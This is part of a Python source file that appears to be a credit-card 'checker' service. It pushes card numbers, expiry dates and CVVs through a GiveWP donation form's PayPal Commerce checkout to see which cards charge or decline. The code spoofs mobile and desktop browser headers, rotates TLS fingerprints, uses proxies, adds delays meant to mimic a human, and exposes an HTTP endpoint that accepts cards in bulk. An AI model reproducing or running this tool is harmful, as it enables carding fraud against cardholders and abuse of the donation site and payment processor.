                "payment-mode":                    "paypal-commerce",
                "give_first":                      first,
                "give_last":                       last,
                "give_email":                      email,
                "give_action":                     "purchase",
                "give-gateway":                    "paypal-commerce",
                "action":                          "give_process_donation",
                "give_ajax":                       "true",
            })
            try:
                hdrs = {**mob_hdrs, "content-type": "application/x-www-form-urlencoded"}
                wp_sess.post(AJAX_URL, data=sf, headers=hdrs)
            except Exception:
                pass

        t2 = threading.Thread(target=seed_session, daemon=True)
        t2.start()

        # -- Step 3: Create PayPal order ---------------------------------------
        fields3 = build_multipart_fields_order(id_form1, id_form2, form_title, nonec, first, last, email)
        ct3, body3 = build_multipart_body(fields3)

        try:
            r3 = wp_sess.post(AJAX_URL + "?action=give_paypal_commerce_create_order",
                              data=body3, headers={**mob_hdrs, "content-type": ct3})
            d3 = r3.json()
        except Exception as e:
            return err("Order create: " + sanitize(str(e)))

        tok = ""
        if isinstance(d3.get("data"), dict):
            tok = d3["data"].get("id", "")
        if not tok:
            return err("No order ID returned")

        # -- Step 4: Confirm payment via PayPal CORS API -----------------------
        braintree_v = f"3.{random.randint(90, 120)}.0-payments-sdk-dev"
        pp_payload  = json.dumps({
            "payment_source": {
                "card": {
                    "number":        cc,
                    "expiry":        f"{yy_full}-{mm}",
                    "security_code": cvv,
                    "attributes": {
                        "verification": {"method": "SCA_WHEN_REQUIRED"}
                    },
                }
            },
            "application_context": {"vault": False},
        }).encode()

        pp_hdrs = {
            "accept":                   "*/*",
            "accept-language":            mob_hdrs["accept-language"],
            "authorization":            f"Bearer {au}",
            "braintree-sdk-version":    braintree_v,
            "content-type":             "application/json",
            "origin":                   "https://assets.braintreegateway.com",
            "paypal-client-metadata-id": metadata_id,
            "referer":                  "https://assets.braintreegateway.com/",
            "sec-ch-ua":                sec_ch_ua,
            "sec-ch-ua-mobile":         "?1",
            "sec-ch-ua-platform":       '"Android"',
            "sec-fetch-dest":           "empty",
            "sec-fetch-mode":           "cors",
            "sec-fetch-site":           "cross-site",
            "user-agent":               mobile_ua,
        }
        # Chrome — sec-ch-ua always present

        try:
            r4    = pp_sess.post(PAYPAL_CONF.format(tok), data=pp_payload, headers=pp_hdrs)
            body4 = r4.text
            d4    = r4.json()
        except Exception as e:
            return err(sanitize(str(e)))

        # PayPal OAuth/token errors (e.g. 401 invalid_token)
        # These happen when the proxy exit IP is blocked by PayPal or the
        # Braintree client token has expired.  Surface clearly instead of
        # falling through to a generic "Declined".
        pp_error = d4.get("error", "").lower()
        if pp_error in ("invalid_token", "unauthorized", "invalid_client"):
            pp_err_desc = d4.get("error_description", pp_error)
            return err(f"PayPal auth error: {pp_err_desc[:80]}")

        pp_status  = d4.get("status", "").upper()
        pp_name    = d4.get("name", "").upper()
        pp_top_msg = d4.get("message", "")

        if pp_status == "PAYER_ACTION_REQUIRED":
            return {"status": "declined", "message": "3DS Required", "raw": pp_status, "time": elapsed()}

        if pp_status not in ("APPROVED", "COMPLETED"):
            text_up = body4.upper()
            details = d4.get("details") if isinstance(d4.get("details"), list) else []
            raw_code, res = parse_decline(text_up, details)
            if res:
                return {"status": res[0], "message": res[1], "raw": raw_code, "time": elapsed()}

            issue_clean = ""
            raw_issue   = pp_status or pp_name
            if details:
                dm = details[0] if isinstance(details[0], dict) else {}
                issue = dm.get("issue", "")
                if issue:
                    raw_issue   = issue
                    issue_clean = title_case(issue.replace("_", " "))
                elif dm.get("description"):
                    issue_clean = title_case(dm["description"])
            if not issue_clean:
                if pp_top_msg:      issue_clean = pp_top_msg[:80]
                elif pp_name:       issue_clean = title_case(pp_name.replace("_", " "))
                elif raw_issue:     issue_clean = title_case(raw_issue.replace("_", " "))
                else:               issue_clean = "Declined"
            if not raw_issue:
                raw_issue = body4[:200]
            return {"status": "declined", "message": issue_clean, "raw": raw_issue, "time": elapsed()}

        # -- Step 5: Approve/capture (desktop headers) -------------------------
        fields5 = build_multipart_fields_order(id_form1, id_form2, form_title, nonec, first, last, email)
        ct5, body5_mp = build_multipart_body(fields5)

        desk_hdrs = {
            "accept":             "*/*",
            "accept-language":    mob_hdrs["accept-language"],
            "origin":             SITE_ORIGIN,
            "priority":           "u=1, i",
            "referer":            SITE_URL,
            "sec-ch-ua":          sec_ch_ua,
            "sec-ch-ua-mobile":   "?0",
            "sec-ch-ua-platform": '"Windows"',
            "sec-fetch-dest":     "empty",
            "sec-fetch-mode":     "cors",
            "sec-fetch-site":     "same-origin",
            "user-agent":         desktop_ua,
        }
        # Small random delay before capture — mimics human form-review
        time.sleep(random.uniform(0.05, 0.4))

        try:
            r5 = wp_sess.post(
                AJAX_URL + f"?action=give_paypal_commerce_approve_order&order={tok}",
                data=body5_mp, headers={**desk_hdrs, "content-type": ct5})
            body5 = r5.text
            d5    = r5.json()
        except Exception as e:
            return err(sanitize(str(e)))

        t_done = elapsed()

        if isinstance(d5, dict):
            data5  = d5.get("data", {}) if isinstance(d5.get("data"), dict) else {}
            order5 = data5.get("order", {}) if isinstance(data5.get("order"), dict) else {}
            units  = order5.get("purchase_units", [])

            if units and isinstance(units[0], dict):
                unit     = units[0]
                payments = unit.get("payments", {}) if isinstance(unit.get("payments"), dict) else {}
                captures = payments.get("captures", [])

                if captures and isinstance(captures[0], dict):
                    cap        = captures[0]
                    cap_status = cap.get("status", "").upper()
                    proc       = cap.get("processor_response", {}) if isinstance(cap.get("processor_response"), dict) else {}
                    resp_code  = proc.get("response_code", "")

                    if cap_status == "COMPLETED":
                        cap_id = cap.get("id", "") or tok
                        return {"status": "charged", "message": f"Charged ${AMOUNT} | {cap_id}", "raw": resp_code, "time": t_done}
                    if cap_status == "DECLINED":
                        if resp_code in PROCESSOR_CODE_MAP:
                            st, msg = PROCESSOR_CODE_MAP[resp_code]
                            return {"status": st, "message": msg, "raw": resp_code, "time": t_done}
                        return {"status": "declined", "message": f"Declined [{resp_code}]", "raw": resp_code, "time": t_done}
                    if cap_status in ("PENDING", "REFUNDED", "FAILED"):
                        return {"status": "declined", "message": f"Capture {title_case(cap_status)}", "raw": cap_status, "time": t_done}

            if not d5.get("success", True):
                err_data = d5.get("data", {})
                err_msg  = ""
                if isinstance(err_data, dict):
                    raw_err = err_data.get("error", "") or err_data.get("message", "")
                    err_msg = raw_err if isinstance(raw_err, str) else json.dumps(raw_err)
                elif err_data is not None:
                    err_msg = str(err_data)
                raw_code, res = parse_decline(err_msg.upper(), None)
                if res:
                    return {"status": res[0], "message": res[1], "raw": raw_code, "time": t_done}
                return {"status": "declined", "message": err_msg or "Declined", "raw": err_msg, "time": t_done}

        raw_code, res = parse_decline(body5.upper(), None)
        if res:
            return {"status": res[0], "message": res[1], "raw": raw_code, "time": t_done}
        return {"status": "declined", "message": "Unknown Decline", "raw": "", "time": t_done}

    finally:
        # Always close sessions to prevent connection leaks
        try:
            wp_sess.close()
        except Exception:
            pass
        try:
            pp_sess.close()
        except Exception:
            pass


def check_card(cc: str, mm: str, yy: str, cvv: str, proxy_raw: str) -> dict:
    return do_check(cc, mm, yy, cvv, proxy_raw)

# =============================================================================
#  HTTP SERVER
# =============================================================================

API_TOKEN = os.environ.get("API_TOKEN", "")

class Handler(BaseHTTPRequestHandler):
    def log_message(self, fmt, *args):
        pass

    def _json(self, code: int, obj: dict):
        body = json.dumps(obj).encode()
        self.send_response(code)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def _get_token(self) -> str:
        parsed = urllib.parse.urlparse(self.path)
        qs = urllib.parse.parse_qs(parsed.query)
        return qs.get("token", [""])[0] or self.headers.get("X-Api-Token", "")

    def _handle(self, cc_val: str, proxy: str):
        if API_TOKEN:
            if self._get_token() != API_TOKEN:
                self._json(401, {"status": "error", "message": "Unauthorized", "raw": "", "time": 0})
                return
        if not cc_val:
            self._json(400, {"status": "error", "message": "cc required: number|mm|yy|cvv", "raw": "", "time": 0})
            return
        parts = cc_val.split("|")
        if len(parts) < 4:
            self._json(400, {"status": "error", "message": "invalid cc format", "raw": "", "time": 0})
            return
        cc, mm, yy, cvv = [p.strip() for p in parts[:4]]
        acquired = _sem.acquire(timeout=120)
        if not acquired:
            self._json(200, {"status": "error", "message": "Server busy", "raw": "", "time": 0})
            return
        try:
            result = check_card(cc, mm, yy, cvv, proxy)
        finally:
            _sem.release()
        self._json(200, result)

    def do_GET(self):
        parsed = urllib.parse.urlparse(self.path)
        qs     = urllib.parse.parse_qs(parsed.query)

        if parsed.path == "/health":
            self._json(200, {
                "ok": True,
                "gate": "paypal/givewp-v2",
                "profiles": len(PROFILES),
                "tls_variants": len(set(p[3] for p in PROFILES)),
            })
            return

        if parsed.path == "/paypal":
            self._handle(qs.get("cc", [""])[0].strip(), qs.get("proxy", [""])[0].strip())
            return

        self._json(404, {"status": "error", "message": "Not found", "raw": "", "time": 0})

    def do_POST(self):
        parsed = urllib.parse.urlparse(self.path)
        if parsed.path != "/paypal":
            self._json(404, {"status": "error", "message": "Not found", "raw": "", "time": 0})
            return

        length = int(self.headers.get("Content-Length", 0))
        if length > 10_000:
            self._json(400, {"status": "error", "message": "Body too large", "raw": "", "time": 0})
            return
        raw = self.rfile.read(length)
        ct  = self.headers.get("Content-Type", "")

        if "application/json" in ct:
            try:
                body = json.loads(raw)
            except Exception:
                self._json(400, {"status": "error", "message": "Invalid JSON", "raw": "", "time": 0})
                return
        else:
            qs   = urllib.parse.parse_qs(raw.decode())
            body = {k: v[0] for k, v in qs.items()}

        self._handle(body.get("cc", "").strip(), body.get("proxy", "").strip())

# =============================================================================
#  ENTRY POINT
# =============================================================================

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 3005))
    variants = len(set(p[3] for p in PROFILES))
    print(f"PayPal/GiveWP API v2  ->  http://localhost:{port}/paypal")
    print(f"Health                ->  http://localhost:{port}/health")
    print(f"Browser profiles      :  {len(PROFILES)} ({variants} TLS variants)")
    print(f"Target site           :  {SITE_URL}")
    print(f"TLS fingerprints      :  Fresh per check (curl_cffi impersonate)")
    if API_TOKEN:
        print("Auth enabled (API_TOKEN set)")
    server = ThreadingHTTPServer(("0.0.0.0", port), Handler)
    server.daemon_threads = True
    server.serve_forever()
